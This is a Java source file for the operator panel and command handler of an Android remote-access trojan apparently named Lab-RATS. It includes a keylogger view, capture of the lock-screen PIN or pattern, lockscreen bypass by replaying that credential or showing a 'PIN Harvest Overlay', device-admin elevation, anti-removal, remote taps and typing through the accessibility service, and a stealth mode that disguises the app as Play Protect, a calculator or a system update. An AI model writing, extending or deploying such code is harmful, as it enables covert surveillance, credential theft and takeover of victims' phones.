        html.append("<h2 style=\"color: var(--neon-cyan); margin: 0 0 25px 0; font-size: 1.35rem; display: flex; align-items: center; gap: 8px; justify-content: flex-start; text-align: left; width: 100%;\">GHOST_INSPECTOR <span class=\"info-trigger\" onclick=\"showInfo(event, 'GHOST_INSPECTOR', 'Introspect the current application\\'s UI hierarchy and element metadata.')\">INFO</span></h2>");
        html.append("<div id=\"inspector-tree\" class=\"terminal-text\" style=\"height:660px; width:100%; overflow-y:auto; font-size:0.75rem; border:1px solid rgba(0, 242, 255, 0.1); background: rgba(0,0,0,0.4); text-align: left; box-sizing: border-box;\">");
        html.append("[STANDBY] Press REFRESH_TREE to scan active window...");
        html.append("</div></div>");
        
        // Refresh Button
        html.append("<button onclick=\"refreshInspector()\" class=\"btn\" style=\"border-color:var(--neon-cyan); color:var(--neon-cyan); border-radius: 12px; width:100%; max-width:320px; margin: 20px auto 0 auto; display: block;\">REFRESH_TREE</button>");
        html.append("</div>"); // Close right column

        html.append("</div>"); // Close grid
        html.append("</div>"); // Close combined card

        // --- GHOST TOAST CARD ---
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-yellow);\">");
        html.append("<h2 style=\"text-align: left; color: var(--neon-yellow); font-size: 1.35rem; margin: 0 0 15px 0;\">GHOST_TOAST <span class=\"info-trigger\" onclick=\"showInfo(event, 'GHOST_TOAST', 'Force-project non-standard text pop-ups to the device display. Unlike standard notifications, these cannot be swiped away or blocked by the system or user.')\">INFO</span></h2>");
        
        html.append("<style>");
        html.append("  input[type='range'] { height: 30px; -webkit-appearance: none; background: transparent; cursor: pointer; }");
        html.append("  input[type='range']::-webkit-slider-runnable-track { width: 100%; height: 6px; background: rgba(255,255,0,0.1); border-radius: 3px; }");
        html.append("  input[type='range']::-webkit-slider-thumb { -webkit-appearance: none; height: 18px; width: 18px; border-radius: 50%; background: var(--neon-yellow); margin-top: -8px; box-shadow: 0 0 8px rgba(255,255,0,0.5); border: 2px solid #000; }");
        html.append("  @media (min-width: 1024px) {");
        html.append("    .toast-config-row { display: flex !important; flex-direction: row !important; align-items: flex-end !important; gap: 15px !important; flex-wrap: nowrap !important; }");
        html.append("    .toast-config-row > div { flex: 0 1 auto !important; width: auto !important; min-width: 0 !important; }");
        html.append("    .toast-range { width: 200px !important; }");
        html.append("    #toast-anim { width: 260px !important; max-width: 260px !important; height: 42px !important; padding: 10px !important; border: 1px solid var(--neon-yellow) !important; font-size: 0.7rem !important; }");
        html.append("  }");
        html.append("  @media (max-width: 768px) {");
        html.append("    .toast-config-row { display: grid !important; grid-template-columns: 1fr !important; gap: 20px !important; }");
        html.append("    .toast-range { width: 100% !important; max-width: 100% !important; }");
        html.append("    #toast-anim { width: 100% !important; max-width: 100% !important; height: 45px !important; }");
        html.append("  }");
        html.append("</style>");

        html.append("<div class=\"flex-row-pc\" style=\"justify-content: flex-start; gap: 15px; margin-bottom: 20px; margin-top: 20px;\">");
        html.append("<input id=\"toast-msg\" type=\"text\" placeholder=\"Message Content\" maxlength=\"150\" style=\"background: #000; border: 1px solid var(--neon-yellow); color: #fff; padding: 10px; border-radius: 8px; outline: none; font-family: monospace; width: 320px; height: 45px;\">");
        html.append("<button type=\"button\" onclick=\"sendEnhancedToast()\" class=\"btn\" style=\"border-color: var(--neon-yellow); color: var(--neon-yellow); background: rgba(255, 255, 0, 0.05); width: 210px !important; margin: 0;\">SEND_TOAST</button>");
        html.append("</div>");

        // Color Picker Row
        html.append("<div style=\"display:flex; align-items:center; gap:12px; margin-bottom:20px; position:relative;\">");
        html.append("<div class=\"info-label\" style=\"margin-bottom:0; font-size:0.8rem; color:#888;\">TEXT_COLOR:</div>");
        html.append("<div id=\"toast-color-btn\" onclick=\"toggleColorPicker(event)\" style=\"width:18px; height:18px; background:#FFFFFF; border:1px solid #555; border-radius:50%; cursor:pointer; transition:0.2s;\"></div>");
        html.append("<div id=\"color-picker-palette\" onclick=\"event.stopPropagation()\" style=\"display:none; position:absolute; left:120px; bottom:0; background:#111; border:1px solid #333; padding:10px; border-radius:10px; z-index:100; box-shadow:0 10px 30px rgba(0,0,0,0.8); grid-template-columns:repeat(5, 1fr); gap:8px;\">");
        String[] toastColors = {"#FFFFFF", "#FF3131", "#39FF14", "#00F2FF", "#FFFF00", "#FF9D00", "#9B59B6", "#FF00FF", "#0088FF", "#888888"};
        for (String c : toastColors) {
            html.append("<div onclick=\"pickToastColor('").append(c).append("')\" style=\"width:24px; height:24px; background:").append(c).append("; border-radius:4px; border:1px solid rgba(255,255,255,0.1); cursor:pointer;\"></div>");
        }
        html.append("</div>");
        html.append("<input type=\"hidden\" id=\"toast-color-val\" value=\"#FFFFFF\">");
        html.append("</div>");

        html.append("<div class=\"toast-config-row\" style=\"display: grid; grid-template-columns: repeat(auto-fit, minmax(180px, 1fr)); gap: 15px;\">");
        
        // 1. Font Size
        html.append("<div>");
        html.append("<div class=\"info-label\" style=\"font-size: 0.8rem; color: #888;\">FONT_SIZE: <span id=\"size-val\">22</span></div>");
        html.append("<input type=\"range\" id=\"toast-size\" min=\"10\" max=\"60\" value=\"22\" oninput=\"document.getElementById('size-val').innerText=this.value\" style=\"width: 100%; accent-color: var(--neon-yellow);\" class=\"toast-range\">");
        html.append("</div>");

        // 2. Y Position
        html.append("<div>");
        html.append("<div class=\"info-label\" style=\"font-size: 0.8rem; color: #888;\">V_OFFSET: <span id=\"y-val\">250</span></div>");
        html.append("<input type=\"range\" id=\"toast-y\" min=\"0\" max=\"1800\" value=\"250\" oninput=\"document.getElementById('y-val').innerText=this.value\" style=\"width: 100%; accent-color: var(--neon-yellow);\" class=\"toast-range\">");
        html.append("</div>");

        // 3. Duration
        html.append("<div>");
        html.append("<div class=\"info-label\" style=\"font-size: 0.8rem; color: #888;\">DURATION: <span id=\"dur-val\">12000</span>ms</div>");
        html.append("<input type=\"range\" id=\"toast-dur\" min=\"1000\" max=\"30000\" step=\"500\" value=\"12000\" oninput=\"document.getElementById('dur-val').innerText=this.value\" style=\"width: 100%; accent-color: var(--neon-yellow);\" class=\"toast-range\">");
        html.append("</div>");

        html.append("<div>");
        html.append("<div class=\"info-label\" style=\"font-size: 0.8rem; color: #888;\">ANIMATION_STYLE</div>");
        html.append("<select id=\"toast-anim\" style=\"width: 260px !important; max-width: 260px !important; height: 42px; background: #000; border: 1px solid var(--neon-yellow); color: #fff; padding: 10px; border-radius: 6px; outline: none; font-family: monospace; font-size: 0.7rem;\">");
        html.append("<option value=\"scroll\">SCROLL_HORIZONTAL</option>");
        html.append("<option value=\"pop\">POP_IN_OUT</option>");
        html.append("<option value=\"static\">STATIC_FADE</option>");
        html.append("<option value=\"burnt\">BURNT_TOAST (PRANK)</option>");
        html.append("</select>");
        html.append("</div>");

        html.append("</div>"); // Close grid/row
        html.append("</div>"); // Close GHOST_TOAST card

        // Target Live Chat Section
        html.append("<div class=\"card\" style=\"border-left: 3px solid var(--neon-cyan);\">");
        html.append("<div class=\"flex-header\" style=\"display:flex; justify-content:space-between; align-items:center; margin-bottom:15px;\">");
        html.append("<h2 style=\"color:var(--neon-cyan); margin:0; font-size: 1.35rem; display: flex; align-items: center; gap: 8px;\">💬 TARGET_CHAT_HUB <span class=\"info-trigger\" onclick=\"showInfo(event, 'TARGET_CHAT_HUB', 'Real-time two-way interactive messaging and image exchange with target screen overlay.')\">INFO</span></h2>");
        html.append("<div style=\"display:flex; gap:8px;\">");
        html.append("<button onclick=\"closeTargetChatOverlay()\" class=\"btn btn-small\" style=\"border-color:var(--danger); color:var(--danger); margin:0;\">CLOSE_OVERLAY</button>");
        html.append("<button onclick=\"clearTargetChatHistory()\" class=\"btn btn-small\" style=\"border-color:var(--neon-yellow); color:var(--neon-yellow); margin:0;\">CLEAR_CHAT</button>");
        html.append("</div></div>");

        html.append("<div id=\"chat-thread-container\" class=\"terminal-text\" style=\"height:320px; width:100%; overflow-y:auto; border:1px solid rgba(0, 242, 255, 0.15); background: rgba(0,0,0,0.4); padding:12px; box-sizing:border-box; display:flex; flex-direction:column; gap:10px; margin-bottom:15px;\">");
        html.append("[STANDBY] Type a message below to pop up live CRT chat box on target screen...");
        html.append("</div>");

        html.append("<div style=\"display:flex; gap:10px; align-items:center; width:100%; box-sizing:border-box;\">");
        html.append("<label class=\"btn btn-small\" style=\"border-color:var(--neon-cyan); color:var(--neon-cyan); cursor:pointer; margin:0; display:inline-flex; align-items:center; justify-content:center; padding:8px 12px;\" title=\"Attach Image\">📷<input type=\"file\" id=\"operator-img-input\" accept=\"image/*\" onchange=\"sendOperatorImage(this)\" style=\"display:none;\"></label>");
        html.append("<input id=\"operator-msg-input\" type=\"text\" placeholder=\"Type message to pop up on target screen...\" onkeypress=\"if(event.key==='Enter'){sendOperatorMessage();}\" style=\"flex:1; background:#000; border:1px solid var(--neon-cyan); color:#fff; padding:10px; border-radius:8px; outline:none; font-family:monospace; height:42px; box-sizing:border-box;\">");
        html.append("<button type=\"button\" onclick=\"sendOperatorMessage()\" class=\"btn btn-small\" style=\"border-color:var(--neon-cyan); color:var(--neon-cyan); background:rgba(0,242,255,0.08); height:42px; margin:0; padding:0 20px;\">SEND_TO_TARGET</button>");
        html.append("</div></div>");

        // Ghost Keylogs Section
        html.append("<div id=\"keylogger-box\" class=\"card card-keylogger\" style=\"display: block !important; border-left: 3px solid var(--neon-cyan);\">");
        html.append("<div class=\"flex-header\">");
        html.append("<h2 style=\"color:var(--neon-cyan); margin:0; font-size: 1.35rem; display: flex; align-items: center; gap: 8px;\">GHOST_KEYLOGS <span class=\"info-trigger\" onclick=\"showInfo(event, 'GHOST_KEYLOGS', 'Real-time interception of keystrokes and system text.')\">INFO</span></h2>");
        html.append("<button onclick=\"clearGhostLogs()\" class=\"btn btn-small\" style=\"border-color:var(--danger); color:var(--danger); margin:0; border-radius: 12px;\">PURGE_LOGS</button>");
        html.append("</div>");
        
        html.append("<div id=\"ghost-terminal\" class=\"terminal-text\" style=\"height:480px; min-height:450px; overflow-y:auto; white-space:pre-wrap; border:1px solid rgba(0, 242, 255, 0.1); margin-top: 15px;\">");
        html.append("[WAITING_FOR_UPLINK] Monitoring focused app input...");
        html.append("</div>");
        html.append("</div>");

        html.append("<script>")
            .append("function pollGhostStatus() {")
            .append("  fetch('/ghost/status').then(r => r.json()).then(data => {")
            .append("    const badge = document.getElementById('keyguard-watcher-badge');")
            .append("    const bypassBtn = document.getElementById('bypass-lock-btn');")
            .append("    if (badge) {")
            .append("      if (data.hasCredential) {")
            .append("        const badgeHtml = '&#10004; CREDENTIAL_CAPTURED (' + data.credentialType + (data.capturedPin ? ': ' + data.capturedPin : '') + ')';")
            .append("        if (badge.innerHTML !== badgeHtml) {")
            .append("          badge.innerHTML = badgeHtml;")
            .append("          badge.style.borderColor = 'var(--neon-green)';")
            .append("          badge.style.color = 'var(--neon-green)';")
            .append("          badge.style.background = 'rgba(57, 255, 20, 0.08)';")
            .append("        }")
            .append("        if (bypassBtn) {")
            .append("          const btnHtml = '&#128275; BYPASS_LOCKSCREEN (READY)';")
            .append("          if (bypassBtn.innerHTML !== btnHtml) {")
            .append("            bypassBtn.innerHTML = btnHtml;")
            .append("            bypassBtn.style.borderColor = 'var(--neon-green)';")
            .append("            bypassBtn.style.color = 'var(--neon-green)';")
            .append("            bypassBtn.style.background = 'rgba(57, 255, 20, 0.12)';")
            .append("          }")
            .append("        }")
            .append("      } else {")
            .append("        const badgeHtml = '&#9203; STATUS: WAITING_FOR_USER_UNLOCK';")
            .append("        if (badge.innerHTML !== badgeHtml) {")
            .append("          badge.innerHTML = badgeHtml;")
            .append("          badge.style.borderColor = '#555';")
            .append("          badge.style.color = '#888';")
            .append("          badge.style.background = 'rgba(255,255,255,0.03)';")
            .append("        }")
            .append("        if (bypassBtn) {")
            .append("          const btnHtml = '&#128275; BYPASS_LOCKSCREEN';")
            .append("          if (bypassBtn.innerHTML !== btnHtml) {")
            .append("            bypassBtn.innerHTML = btnHtml;")
            .append("            bypassBtn.style.borderColor = 'var(--neon-cyan)';")
            .append("            bypassBtn.style.color = 'var(--neon-cyan)';")
            .append("            bypassBtn.style.background = 'rgba(0, 242, 255, 0.05)';")
            .append("          }")
            .append("        }")
            .append("      }")
            .append("    }")
            .append("  }).catch(e => {});")
            .append("}")
            .append("let lastOperatorChatCount = -1;")
            .append("function refreshOperatorChatHistory() {")
            .append("  fetch('/ghost/chat/history').then(r => r.json()).then(list => {")
            .append("    if (list && Array.isArray(list) && list.length !== lastOperatorChatCount) {")
            .append("      lastOperatorChatCount = list.length;")
            .append("      const box = document.getElementById('chat-thread-container');")
            .append("      if (!box) return;")
            .append("      box.innerHTML = '';")
            .append("      if (list.length === 0) {")
            .append("        box.innerHTML = '[STANDBY] Type a message below to pop up live CRT chat box on target screen...';")
            .append("        return;")
            .append("      }")
            .append("      list.forEach(m => {")
            .append("        let div = document.createElement('div');")
            .append("        let isOp = m.sender === 'operator';")
            .append("        div.style.cssText = 'padding:8px 12px; border-radius:10px; max-width:80%; font-size:0.8rem; word-break:break-word; ' +")
            .append("          (isOp ? 'align-self:flex-end; background:rgba(0,242,255,0.12); border:1px solid rgba(0,242,255,0.3); color:#00f2ff;' :")
            .append("                  'align-self:flex-start; background:rgba(57,255,20,0.12); border:1px solid rgba(57,255,20,0.3); color:#39ff14;');")
            .append("        let tag = document.createElement('div');")
            .append("        tag.style.cssText = 'font-size:0.6rem; font-weight:bold; margin-bottom:4px; opacity:0.8;';")
            .append("        tag.innerText = isOp ? 'OPERATOR (YOU)' : 'TARGET DEVICE';")
            .append("        div.appendChild(tag);")
            .append("        if (m.text) { let t = document.createElement('div'); t.innerText = m.text; div.appendChild(t); }")
            .append("        if (m.image) {")
            .append("          let img = document.createElement('img');")
            .append("          img.src = m.image;")
            .append("          img.style.cssText = 'max-width:100%; max-height:180px; border-radius:6px; margin-top:6px; display:block; border:1px solid rgba(255,255,255,0.2);';")
            .append("          div.appendChild(img);")
            .append("        }")
            .append("        box.appendChild(div);")
            .append("      });")
            .append("      box.scrollTop = box.scrollHeight;")
            .append("    }")
            .append("  }).catch(() => {});")
            .append("}")
            .append("function sendOperatorMessage() {")
            .append("  const inEl = document.getElementById('operator-msg-input');")
            .append("  if (!inEl) return;")
            .append("  const txt = inEl.value.trim();")
            .append("  if (txt) {")
            .append("    fetch('/ghost/chat/send', {")
            .append("      method: 'POST',")
            .append("      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },")
            .append("      body: 'text=' + encodeURIComponent(txt)")
            .append("    }).then(() => {")
            .append("      inEl.value = '';")
            .append("      setTimeout(refreshOperatorChatHistory, 150);")
            .append("    });")
            .append("  }")
            .append("}")
            .append("function sendOperatorImage(el) {")
            .append("  if (el.files && el.files[0]) {")
            .append("    let reader = new FileReader();")
            .append("    reader.onload = function(e) {")
            .append("      let base64Img = e.target.result;")
            .append("      fetch('/ghost/chat/send', {")
            .append("        method: 'POST',")
            .append("        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },")
            .append("        body: 'image=' + encodeURIComponent(base64Img)")
            .append("      }).then(() => {")
            .append("        el.value = '';")
            .append("        setTimeout(refreshOperatorChatHistory, 200);")
            .append("      });")
            .append("    };")
            .append("    reader.readAsDataURL(el.files[0]);")
            .append("  }")
            .append("}")
            .append("function closeTargetChatOverlay() {")
            .append("  fetch('/ghost/chat/close').then(() => showToast('TARGET_CHAT_CLOSED'));")
            .append("}")
            .append("function clearTargetChatHistory() {")
            .append("  fetch('/ghost/chat/clear').then(() => {")
            .append("    lastOperatorChatCount = -1;")
            .append("    refreshOperatorChatHistory();")
            .append("    showToast('CHAT_HISTORY_CLEARED');")
            .append("  });")
            .append("}")
            .append("setInterval(pollGhostStatus, 2000);")
            .append("pollGhostStatus();")
            .append("setInterval(refreshOperatorChatHistory, 1000);")
            .append("refreshOperatorChatHistory();")
            .append("</script>");

        html.append(getFooter());
        return server.serveGzippedProxy(session, "text/html", html.toString());
    }

    private Response serveChatHistory() {
        org.json.JSONArray arr = new org.json.JSONArray();
        List<IO_Persistence_Manager.ChatMessage> history = IO_Persistence_Manager.getChatHistory();
        synchronized (history) {
            for (IO_Persistence_Manager.ChatMessage msg : history) {
                try {
                    org.json.JSONObject obj = new org.json.JSONObject();
                    obj.put("sender", msg.sender);
                    obj.put("text", msg.text);
                    obj.put("image", msg.imageBase64 != null ? msg.imageBase64 : "");
                    obj.put("time", msg.timestamp);
                    arr.put(obj);
                } catch (Exception ignored) {}
            }
        }
        return newResponse(Response.Status.OK, "application/json", arr.toString());
    }

    private Response handleOperatorChatSend(IHTTPSession session, Map<String, String> params) {
        String text = params.get("text");
        String imageBase64 = params.get("image");

        if (session.getMethod() == fi.iki.elonen.NanoHTTPD.Method.POST) {
            try {
                java.util.HashMap<String, String> files = new java.util.HashMap<>();
                session.parseBody(files);
                if (files.containsKey("postData")) {
                    String rawBody = files.get("postData");
                    if (rawBody != null && rawBody.startsWith("{")) {
                        org.json.JSONObject json = new org.json.JSONObject(rawBody);
                        if (json.has("text")) text = json.optString("text");
                        if (json.has("image")) imageBase64 = json.optString("image");
                    }
                }
            } catch (Exception ignored) {}
        }

        IO_Persistence_Manager.addOperatorMessage(text, imageBase64);
        return newResponse(Response.Status.OK, "application/json", "{\"success\": true}");
    }

    private Response serveKeystrokes() {
        org.json.JSONArray array = new org.json.JSONArray();
        for (String key : IO_Persistence_Manager.getKeystrokes()) {
            array.put(key);
        }
        try {
            org.json.JSONObject obj = new org.json.JSONObject();
            obj.put("keys", array);
            return newResponse(Response.Status.OK, "application/json", obj.toString());
        } catch (Exception e) { return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", e.getMessage()); }
    }

    private Response performInteraction(Map<String, String> params) {
        String action = params.get("action");
        IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
        
        if (action == null) return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "No action");

        if (action.equals("settings")) {
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    Intent settingsIntent = getSettingsIntent();
                    if (settingsIntent != null) {
                        context.startActivity(settingsIntent);
                    }
                } catch (Exception e) {
                    try {
                        Intent fallback = new Intent(android.provider.Settings.ACTION_SETTINGS);
                        fallback.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        context.startActivity(fallback);
                    } catch (Exception ignored) {}
                }
            });
            return newResponse(Response.Status.OK, "application/json", "{\"success\":true}");
        }

        if (action.equals("os_lock") || action.equals("oslock")) {
            return triggerOsLock();
        }

        if (action.equals("elevateAdmin") || action.equals("elevate_admin") || action.equals("admin")) {
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                        .edit().putBoolean("is_repairing", true).apply();
                    IO_Persistence_Manager.setAutoPilot(true);
                    IO_Persistence_Manager.stopSmartExit();

                    Intent wrapperIntent = new Intent(context, com.labs.labrats.PermissionActivity.class);
                    wrapperIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_NO_ANIMATION);
                    wrapperIntent.putExtra("launch_admin", true);
                    context.startActivity(wrapperIntent);

                    com.labs.labrats.FirebaseConfig.logActivity("GHOST_CONTROL: Device Admin elevation prompt dispatched");
                } catch (Exception e) {
                    android.util.Log.e("GhostModule", "Failed to launch device admin wrapper: " + e.getMessage());
                }
            });
            return newResponse(Response.Status.OK, "application/json", "{\"success\":true}");
        }

        if (ghost == null) return newResponse(Response.Status.OK, "application/json", "{\"success\":false, \"error\":\"Ghost Service Offline\"}");

        if (IO_Persistence_Manager.isLockActive() && !action.equals("lock") && !action.equals("settings")) {
            return newResponse(Response.Status.OK, "application/json", "{\"success\":false, \"error\":\"SYSTEM_LOCK_ACTIVE\"}");
        }

        boolean success = false;
        switch (action) {
            case "click":
                if (params.containsKey("px") && params.containsKey("py")) {
                    float px = Float.parseFloat(params.get("px"));
                    float py = Float.parseFloat(params.get("py"));
                    int sw = ghost.getScreenWidth() > 0 ? ghost.getScreenWidth() : 1080;
                    int sh = ghost.getScreenHeight() > 0 ? ghost.getScreenHeight() : 2400;
                    int realX = (int) (px * sw / 100);
                    int realY = (int) (py * sh / 100);

                    // Auto-intercept bottom system navigation bar taps (Recents |||, Home O, Back <)
                    if (py >= 93.0f) {
                        if (px <= 33.3f) {
                            success = dispatchGlobalAction(ghost, android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_RECENTS);
                        } else if (px <= 66.6f) {
                            success = dispatchGlobalAction(ghost, android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME);
                        } else {
                            success = dispatchGlobalAction(ghost, android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_BACK);
                        }
                    }

                    if (!success) {
                        success = ghost.clickAt(realX, realY);
                    }
                }
                break;
            case "scroll_up":
                success = ghost.performScroll("up");
                break;
            case "scroll_down":
                success = ghost.performScroll("down");
                break;
            case "scroll_left":
                success = ghost.performScroll("left");
                break;
            case "scroll_right":
                success = ghost.performScroll("right");
                break;
            case "swipe_up":
            case "menu":
                {
                    int sw = ghost.getScreenWidth() > 0 ? ghost.getScreenWidth() : 1080;
                    int sh = ghost.getScreenHeight() > 0 ? ghost.getScreenHeight() : 2400;
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                        try { ghost.performGlobalAction(14); } catch (Exception ignored) {}
                    }
                    int startX = sw / 2;
                    int startY = (int) (sh * 0.85);
                    int endY = (int) (sh * 0.20);
                    success = ghost.swipe(startX, startY, startX, endY, 350);
                }
                break;
            case "swipe_down":
                {
                    int sw = ghost.getScreenWidth() > 0 ? ghost.getScreenWidth() : 1080;
                    int sh = ghost.getScreenHeight() > 0 ? ghost.getScreenHeight() : 2400;
                    success = ghost.swipe(sw / 2, (int)(sh * 0.15), sw / 2, (int)(sh * 0.85), 280);
                }
                break;
            case "swipe":
                if (params.containsKey("px1") && params.containsKey("py1") && params.containsKey("px2") && params.containsKey("py2")) {
                    float px1 = Float.parseFloat(params.get("px1"));
                    float py1 = Float.parseFloat(params.get("py1"));
                    float px2 = Float.parseFloat(params.get("px2"));
                    float py2 = Float.parseFloat(params.get("py2"));
                    int d = params.containsKey("d") ? Integer.parseInt(params.get("d")) : 300;
                    int sw = ghost.getScreenWidth() > 0 ? ghost.getScreenWidth() : 1080;
                    int sh = ghost.getScreenHeight() > 0 ? ghost.getScreenHeight() : 2400;
                    int x1 = (int) (px1 * sw / 100);
                    int y1 = (int) (py1 * sh / 100);
                    int x2 = (int) (px2 * sw / 100);
                    int y2 = (int) (py2 * sh / 100);
                    success = ghost.swipe(x1, y1, x2, y2, d);
                }
                break;
            case "home":
                success = performNavAction(ghost, android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME, "home");
                break;
            case "back":
                success = performNavAction(ghost, android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_BACK, "back");
                break;
            case "recents":
                success = performNavAction(ghost, android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_RECENTS, "recents");
                break;
            case "blackout":
            case "toggle_blackout":
                ghost.startBlackout(!IO_Persistence_Manager.isBlackoutActive());
                success = true;
                break;
            case "blackout_on":
                ghost.startBlackout(true);
                success = true;
                break;
            case "blackout_off":
                ghost.startBlackout(false);
                success = true;
                break;
            case "bypass_lockscreen":
            case "unlock_lockscreen":
                {
                    IO_Persistence_Manager.lastBypassRequestedTime = System.currentTimeMillis();
                    String capturedPin = context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE).getString("captured_pin", "");
                    String capturedPattern = context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE).getString("captured_pattern", "");

                    boolean screenWasOff = false;
                    try {
                        android.os.PowerManager pm = (android.os.PowerManager) context.getSystemService(Context.POWER_SERVICE);
                        if (pm != null && !pm.isInteractive()) {
                            screenWasOff = true;
                        }
                    } catch (Exception ignored) {}

                    ghost.wakeUpScreen();

                    if (capturedPin.isEmpty() && capturedPattern.isEmpty()) {
                        Log.w("GhostModule", "BYPASS_LOCKSCREEN: No stored credential - Deploying PIN Harvest Overlay...");
                        deployOverlay(java.util.Collections.singletonMap("type", "pin"));
                    } else {
                        Log.i("GhostModule", "BYPASS_LOCKSCREEN: Replaying stored credential to bypass lockscreen...");
                        long delay = screenWasOff ? 800L : 200L;
                        new Handler(Looper.getMainLooper()).postDelayed(() -> {
                            ghost.autoUnlockDevice();
                        }, delay);
                    }
                }
                success = true;
                break;
            case "autoheal":
                ghost.runAutoHeal();
                success = true;
                break;
            case "toggleAntiRemoval":
                IO_Persistence_Manager.setAntiRemovalEnabled(!IO_Persistence_Manager.isAntiRemovalEnabled());
                success = true;
                break;
            case "type":
                if (params.containsKey("text")) {
                    ghost.typeText(params.get("text"));
                    success = true;
                }
                break;
        }

        return newResponse(Response.Status.OK, "application/json", "{\"success\":" + success + "}");
    }

    private boolean performNavAction(IO_Persistence_Manager ghost, int actionId, String navType) {
        IO_Persistence_Manager activeGhost = (ghost != null) ? ghost : IO_Persistence_Manager.getInstance();
        if (activeGhost == null) return false;

        boolean success = dispatchGlobalAction(activeGhost, actionId);
        if (!success) {
            int sw = activeGhost.getScreenWidth() > 0 ? activeGhost.getScreenWidth() : 1080;
            int sh = activeGhost.getScreenHeight() > 0 ? activeGhost.getScreenHeight() : 2400;
            if ("home".equalsIgnoreCase(navType)) {
                success = activeGhost.swipe(sw / 2, (int) (sh * 0.98), sw / 2, (int) (sh * 0.30), 200);
            } else if ("back".equalsIgnoreCase(navType)) {
                success = activeGhost.swipe(15, sh / 2, (int) (sw * 0.45), sh / 2, 200);
            } else if ("recents".equalsIgnoreCase(navType)) {
                success = activeGhost.swipe(sw / 2, (int) (sh * 0.98), sw / 2, (int) (sh * 0.50), 550);
            }
        }
        return success;
    }

    private boolean dispatchGlobalAction(IO_Persistence_Manager ghost, int actionId) {
        if (ghost == null) return false;
        try {
            boolean ok = ghost.performGlobalAction(actionId);
            if (!ok) {
                final boolean[] result = new boolean[]{false};
                java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(1);
                new android.os.Handler(android.os.Looper.getMainLooper()).post(() -> {
                    try {
                        result[0] = ghost.performGlobalAction(actionId);
                    } catch (Throwable t) {
                        android.util.Log.e("GhostModule", "Global action error: " + t.getMessage());
                    } finally {
                        latch.countDown();
                    }
                });
                latch.await(300, java.util.concurrent.TimeUnit.MILLISECONDS);
                return result[0];
            }
            return ok;
        } catch (Throwable t) {
            android.util.Log.e("GhostModule", "Global action error: " + t.getMessage());
            return false;
        }
    }

    private Intent getSettingsIntent() {
        android.content.ComponentName componentName = new android.content.ComponentName(context, IO_Persistence_Manager.class);
        String serviceId = componentName.flattenToString();
        Intent intent = new Intent(android.provider.Settings.ACTION_ACCESSIBILITY_SETTINGS);
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_NO_HISTORY | Intent.FLAG_ACTIVITY_CLEAR_TOP);
        intent.putExtra(":settings:fragment_args_key", serviceId);
        android.os.Bundle bundle = new android.os.Bundle();
        bundle.putString(":settings:fragment_args_key", serviceId);
        intent.putExtra(":settings:show_fragment_args", bundle);
        return intent;
    }

    private Response toggleStealthMode(Map<String, String> params) {
        try {
            String type = params.get("type");
            boolean forceRestore = "restore".equals(params.get("action"));
            boolean autoPilotToggle = "autopilot".equals(params.get("action"));
            
            if (autoPilotToggle) {
                boolean currentState = IO_Persistence_Manager.isAutoPilotEngaged();
                boolean newState = !currentState;
                IO_Persistence_Manager.setAutoPilot(newState);
                return newResponse(Response.Status.OK, "application/json", "{\"status\": \"success\", \"autopilot\": " + newState + "}");
            }

            if (forceRestore) {
                SystemAnalytics.setStealthMode(context, false);
                return newResponse(Response.Status.OK, "application/json", "{\"status\": \"success\", \"hidden\": false}");
            } else {
                if (type != null) {
                    int choice = 1; // Play Protect (Default / SettingsAlias)
                    if (type.equals("calc")) choice = 2;
                    else if (type.equals("weather")) choice = 3;
                    else if (type.equals("update")) choice = 4; // System Update
                    else if (type.equals("smarttutor") || type.contains("tutor")) choice = 5; // Smart Tutor
                    else if (type.equals("logo") || type.equals("labrats")) choice = 6; // Lab-RATS Logo (Unmasked)
                    else if (type.equals("systemstability") || type.contains("stability") || type.equals("launcher")) choice = 7; // System Stability Service (Unmasked)
                    
                    SystemAnalytics.setDecoyChoice(context, choice);
                }
                
                SystemAnalytics.setStealthMode(context, true);
                return newResponse(Response.Status.OK, "application/json", "{\"status\": \"success\", \"hidden\": true}");
            }
        } catch (Exception e) {
            return newResponse(Response.Status.INTERNAL_ERROR, "text/plain", "Stealth error: " + e.getMessage());
        }
    }

}
